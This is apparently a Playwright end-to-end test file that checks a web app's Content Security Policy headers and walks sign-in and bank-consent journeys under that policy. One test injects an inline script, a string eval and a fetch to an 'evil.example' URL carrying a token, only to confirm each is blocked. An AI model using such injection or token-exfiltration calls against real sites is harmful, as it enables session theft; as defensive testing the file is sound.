import { readFile } from 'node:fs/promises';
import { test, expect, type APIRequestContext, type Page, type Route } from './support/cspTest.js';
import { FULL_STACK, STACK } from './support/stack.js';
import { BackendApi, signInWithTokens, uniqueEmail, type AuthTokens } from './support/api.js';

// SEC-001. The e2e stack serves the production build with `vite preview`, which sends the
// headers of `dist/_headers` (what Cloudflare Pages sends). Every test of the suite fails on a
// CSP violation (support/cspTest.ts); the journeys below are the ones no other spec walks.
test.skip(!FULL_STACK, 'needs the e2e stack (TEST_ENV=e2e)');

const HEADERS_FILE = new URL('../dist/_headers', import.meta.url);
const API_ORIGIN = new URL(STACK.apiUrl).origin;
const GOOGLE_GSI = 'https://accounts.google.com/gsi/';
const MOCK_BANK_ORIGIN = 'https://mock.gocardless.test';

/** The `/*` block of a Cloudflare Pages `_headers` file as lower-case name and value pairs. */
async function readPagesHeaders(): Promise<Array<[string, string]>> {
  const lines = (await readFile(HEADERS_FILE, 'utf8')).split('\n');
  expect(lines[0]).toBe('/*');

  return lines
    .slice(1)
    .filter((line) => line.trim() !== '')
    .map((line): [string, string] => {
      const separator = line.indexOf(':');

      return [line.slice(0, separator).trim().toLowerCase(), line.slice(separator + 1).trim()];
    });
}

function directives(csp: string): Map<string, string[]> {
  return new Map(
    csp.split(';').map((part): [string, string[]] => {
      const [name = '', ...sources] = part.trim().split(/\s+/);

      return [name, sources];
    }),
  );
}

/** A signed-in user who may connect a bank: that needs two-factor sign-in on the account. */
async function signInForBank(page: Page, request: APIRequestContext): Promise<AuthTokens> {
  const api = new BackendApi(request);
  const tokens = await api.register(uniqueEmail('csp-bank'));
  await api.enrollTotp(tokens.accessToken);
  await signInWithTokens(page, tokens);

  return tokens;
}

/**
 * The mock connector (BANK_MOCK_ENABLED) hands out a consent URL on a host that does not exist:
 * answer it the way the bank's own page would.
 */
async function answerAsMockBank(route: Route): Promise<void> {
  await route.fulfill({
    status: 200,
    contentType: 'text/html',
    body: '<h1>Mock bank consent</h1>',
  });
}

/**
 * Stands in for Google Identity Services at its real URL: the button hands the page an ID token
 * the way Google does after the user picks an account. The token comes from the page's
 * `__e2eGoogleCredential` binding (a call outside the page, so the policy's connect-src is not
 * widened): it is signed by the fake Google of the e2e stack, whose key set the backend trusts.
 */
const STUB_GIS_SCRIPT = `
window.google = { accounts: { id: {
  initialize: function (options) { this.options = options; },
  renderButton: function (parent) {
    var self = this;
    var button = document.createElement('button');
    button.type = 'button';
    button.textContent = 'Continue with Google';
    button.addEventListener('click', function () {
      window.__e2eGoogleCredential(self.options.client_id, self.options.nonce).then(function (credential) {
        self.options.callback({ credential: credential });
      });
    });
    parent.appendChild(button);
  },
} } };
`;

/** An ID token for `email`, signed by the fake Google that the backend takes its keys from. */
async function signGoogleIdToken(
  request: APIRequestContext,
  clientId: string,
  nonce: string,
  email: string,
): Promise<string> {
  // One Google subject per e-mail: the account is found by subject first.
  const query = new URLSearchParams({ aud: clientId, nonce, email, sub: `e2e-${email}` });
  const response = await request.get(`${STACK.fakeGoogleUrl}/__e2e/id-token?${query.toString()}`);
  expect(response.ok(), 'the fake Google of the e2e stack must be running').toBe(true);
  const body: { idToken: string } = await response.json();

  return body.idToken;
}

test.describe('security headers of the served build', () => {
  test('sends the headers of dist/_headers on pages, deep links and assets', async ({
    request,
  }) => {
    const expected = await readPagesHeaders();
    expect(expected.map(([name]) => name)).toEqual([
      'content-security-policy',
      'x-frame-options',
      'x-content-type-options',
      'referrer-policy',
      'permissions-policy',
    ]);

    for (const path of ['/', '/login', '/bank/consent/callback', '/theme-boot.js']) {
      const response = await request.get(`${STACK.webUrl}${path}`);
      expect(response.status(), path).toBe(200);
      for (const [name, value] of expected) {
        expect(response.headers()[name], `${name} on ${path}`).toBe(value);
      }
    }
  });

  test('keeps the policy strict: no inline or eval scripts, calls only to the API and Google', async ({
    request,
  }) => {
    const headers = (await request.get(`${STACK.webUrl}/login`)).headers();
    const csp = directives(headers['content-security-policy'] ?? '');

    expect(csp.get('default-src')).toEqual(["'self'"]);
    expect(csp.get('script-src')).toEqual(["'self'", GOOGLE_GSI]);
    expect(csp.get('connect-src')).toEqual(["'self'", API_ORIGIN, GOOGLE_GSI]);
    expect(csp.get('frame-src')).toEqual([GOOGLE_GSI]);
    expect(csp.get('frame-ancestors')).toEqual(["'none'"]);
    expect(csp.get('object-src')).toEqual(["'none'"]);
    expect(csp.get('base-uri')).toEqual(["'self'"]);
    expect(csp.get('form-action')).toEqual(["'self'"]);
    expect(headers['x-content-type-options']).toBe('nosniff');
    expect(headers['referrer-policy']).toBe('strict-origin-when-cross-origin');
    expect(headers['permissions-policy']).toContain('camera=()');
  });
});

test.describe('the policy is enforced', () => {
  test.use({ allowCspViolations: true });

  test('blocks an injected inline script, eval and a call to a foreign origin, and reports each', async ({
    page,
    cspViolations,
  }) => {
    await page.goto('/login');
    await expect(page.getByRole('button', { name: 'Log in' })).toBeVisible();
    // The app itself is clean up to here: whatever is recorded next comes from the attack.
    expect(cspViolations).toEqual([]);

    const outcome = await page.evaluate(async () => {
      const script = document.createElement('script');
      script.textContent = 'window.__pbInjected = true;';
      document.head.appendChild(script);
      // A string timer is eval: the policy has no 'unsafe-eval', so it must never run.
      setTimeout('window.__pbEvaluated = true;', 0);
      const fetchBlocked = await fetch('https://evil.example/steal?token=x').then(
        () => false,
        () => true,
      );

      await new Promise((resolve) => setTimeout(resolve, 100));

      return {
        injected: Reflect.get(window, '__pbInjected') === true,
        evaluated: Reflect.get(window, '__pbEvaluated') === true,
        fetchBlocked,
      };
    });

    expect(outcome).toEqual({
      injected: false,
      evaluated: false,
      fetchBlocked: true,
    });
    await expect
      .poll(() => cspViolations.map((violation) => violation.directive).sort())
      .toEqual(['connect-src', 'script-src', 'script-src-elem']);
    expect(cspViolations.find((v) => v.directive === 'connect-src')?.blockedUri).toContain(
      'evil.example',
    );
  });
});

test.describe('journeys under the production policy', () => {
  test('signs in with an emailed magic link', async ({ page, request }) => {
    const api = new BackendApi(request);
    const email = uniqueEmail('csp-magic');
    await api.register(email);

    await page.goto('/auth/magic-link');
    await page.getByLabel('Email').fill(email);
    await page.getByRole('button', { name: 'Send sign-in link' }).click();
    await expect(page.getByText('Check your email — we sent you a sign-in link.')).toBeVisible();

    const token = await api.magicLinkToken(email);
    await page.goto(`/auth/magic-link?token=${token}`);

    await expect(page).toHaveURL(/\/dashboard$/);
    expect(await page.evaluate(() => localStorage.getItem('pb_access_token'))).not.toBeNull();
  });

  test('loads the Polish messages and the self-hosted font', async ({ page }) => {
    await page.addInitScript(() => {
      localStorage.setItem('pb_locale', 'pl');
    });
    const fontResponse = page.waitForResponse((response) => /\.woff2$/.test(response.url()));
    await page.goto('/login');

    await expect(page.getByRole('button', { name: 'Zaloguj się' })).toBeVisible();
    const font = await fontResponse;
    expect(font.status()).toBe(200);
    expect(new URL(font.url()).origin).toBe(new URL(STACK.webUrl).origin);
    expect(
      await page.evaluate(async () => {
        await document.fonts.ready;

        return Array.from(document.fonts).some((face) => face.status === 'loaded');
      }),
    ).toBe(true);
  });

  test('leaves for the bank, comes back through the consent callback and shows the connection', async ({
    page,
    request,
  }) => {
    await signInForBank(page, request);
    await page.route(`${MOCK_BANK_ORIGIN}/**`, answerAsMockBank);
    // The page leaves for the bank right after this answer, which drops the body: keep a copy.
    const created = { connectionId: '' };
    await page.route(`${STACK.apiUrl}/bank-connections`, async (route) => {
      if (route.request().method() !== 'POST') {
        await route.fallback();

        return;
      }
      const response = await route.fetch();
      const body: { connectionId?: string; id?: string } = await response.json();
      created.connectionId = body.connectionId ?? body.id ?? '';
      await route.fulfill({ response });
    });

    await page.goto('/bank-connections/new');
    await page.getByRole('button', { name: 'PKO BP' }).click();
    await page.getByRole('button', { name: 'Next' }).click();
    await page.getByRole('button', { name: 'Continue to your bank' }).click();
    await expect(page).toHaveURL(
      (url) =>
        url.origin === MOCK_BANK_ORIGIN &&
        url.pathname === '/consent' &&
        url.searchParams.has('ref'),
    );
    expect(new URL(page.url()).searchParams.get('redirect')).toBe(
      `${STACK.webUrl}/bank/consent/callback`,
    );

    expect(created.connectionId).toBeTruthy();
    const connection = created;

    // The bank sends the user back with `code` and `state`; the callback page completes the
    // consent on the API (GET /bank-connections/:id/complete) and opens the connections list.
    const completed = page.waitForResponse((response) =>
      response
        .url()
        .startsWith(`${STACK.apiUrl}/bank-connections/${connection.connectionId}/complete?`),
    );
    await page.goto(
      `/bank/consent/callback?code=mock-code&state=${connection.connectionId}.nonce.mac`,
    );

    expect((await completed).status()).toBe(200);
    await expect(page).toHaveURL(/\/bank-connections\?connected=1$/);
    const listItem = page.getByRole('list', { name: 'Bank connections' }).getByRole('listitem');
    await expect(listItem).toHaveCount(1);
    await expect(listItem.getByRole('heading', { name: /^PKO/ })).toBeVisible();
    await expect(listItem.getByText('Connected', { exact: true })).toBeVisible();
  });

  test('returns to the connections list with an error when the bank reports a refusal', async ({
    page,
    request,
  }) => {
    await signInForBank(page, request);

    await page.goto('/bank/consent/callback?error=access_denied&state=x');

    await expect(page).toHaveURL(/\/bank-connections\?error=consent_failed$/);
    await expect(page.getByRole('main')).toBeVisible();
  });

  // Loads the real Google Identity Services script (network), and never skips: a stub would
  // prove nothing about what Google's code needs from the policy. The API of the e2e stack has
  // no Google client id, so its two Google answers are given here; Google refuses the unknown
  // client id inside its own frame, after the policy has let the script, stylesheet and frame
  // through.
  test('renders the real Google sign-in button', async ({ page }) => {
    const script = page.waitForResponse(`${GOOGLE_GSI}client`);
    const style = page.waitForResponse(`${GOOGLE_GSI}style`);
    const frame = page.waitForRequest((request) => request.url().startsWith(`${GOOGLE_GSI}button`));

    await page.goto('/login');

    expect((await script).status()).toBe(200);
    expect((await style).status()).toBe(200);
    expect((await frame).frame().parentFrame()).toBe(page.mainFrame());
    const slot = page.getByTestId('google-signin');
    await expect(slot.getByRole('button')).toBeVisible();
    await expect
      .poll(async () => (await slot.locator('iframe').getAttribute('src')) ?? '')
      .toContain(`${GOOGLE_GSI}button?`);
    const frameUrl = new URL((await slot.locator('iframe').getAttribute('src')) ?? '');
    expect(`${frameUrl.origin}${frameUrl.pathname}`).toBe(`${GOOGLE_GSI}button`);
    // Password login still works on the same page.
    await expect(page.getByRole('button', { name: 'Log in' })).toBeEnabled();
  });

  // The whole sign-in under the policy, against the real API: Google's script is served at its
  // real URL by a stub (the real account chooser needs a Google account), the page asks the API
  // for a nonce, the button returns an ID token signed with the key the backend fetched from the
  // fake Google (GOOGLE_JWKS_URL), POST /auth/google verifies it for real (signature, issuer,
  // audience, nonce), and the session opens the dashboard. Fails, never skips, when the fake
  // Google is not running.
  test('completes a Google sign-in against the API and opens the signed-in app', async ({
    page,
    request,
  }) => {
    const email = uniqueEmail('csp-google');
    await page.exposeFunction(
      '__e2eGoogleCredential',
      (clientId: string, nonce: string): Promise<string> =>
        signGoogleIdToken(request, clientId, nonce, email),
    );
    await page.route(`${GOOGLE_GSI}client`, (route) =>
      route.fulfill({ status: 200, contentType: 'text/javascript', body: STUB_GIS_SCRIPT }),
    );
    const signIn = page.waitForResponse(
      (response) =>
        response.url() === `${STACK.apiUrl}/auth/google` && response.request().method() === 'POST',
    );

    await page.goto('/login');
    await page.getByTestId('google-signin').getByRole('button').click();

    expect((await signIn).status()).toBe(201);
    await expect(page).toHaveURL(/\/dashboard$/);
    // A new Google account is a new user: the dashboard route opens its onboarding.
    await expect(page.getByRole('heading', { name: 'Choose your language' })).toBeVisible();
    const accessToken = await page.evaluate(() => localStorage.getItem('pb_access_token'));
    expect(accessToken).toBeTruthy();
    const me = await request.get(`${STACK.apiUrl}/users/me`, {
      headers: { authorization: `Bearer ${accessToken}` },
    });
    expect(me.status()).toBe(200);
    expect(await me.json()).toMatchObject({ email });
  });

  test('refuses a Google token the backend does not trust and stays on the login page', async ({
    page,
  }) => {
    await page.exposeFunction('__e2eGoogleCredential', (): string => 'not.a.signed-token');
    await page.route(`${GOOGLE_GSI}client`, (route) =>
      route.fulfill({ status: 200, contentType: 'text/javascript', body: STUB_GIS_SCRIPT }),
    );
    const signIn = page.waitForResponse(
      (response) =>
        response.url() === `${STACK.apiUrl}/auth/google` && response.request().method() === 'POST',
    );

    await page.goto('/login');
    await page.getByTestId('google-signin').getByRole('button').click();

    expect((await signIn).status()).toBe(401);
    await expect(page).toHaveURL(/\/login$/);
  });
});
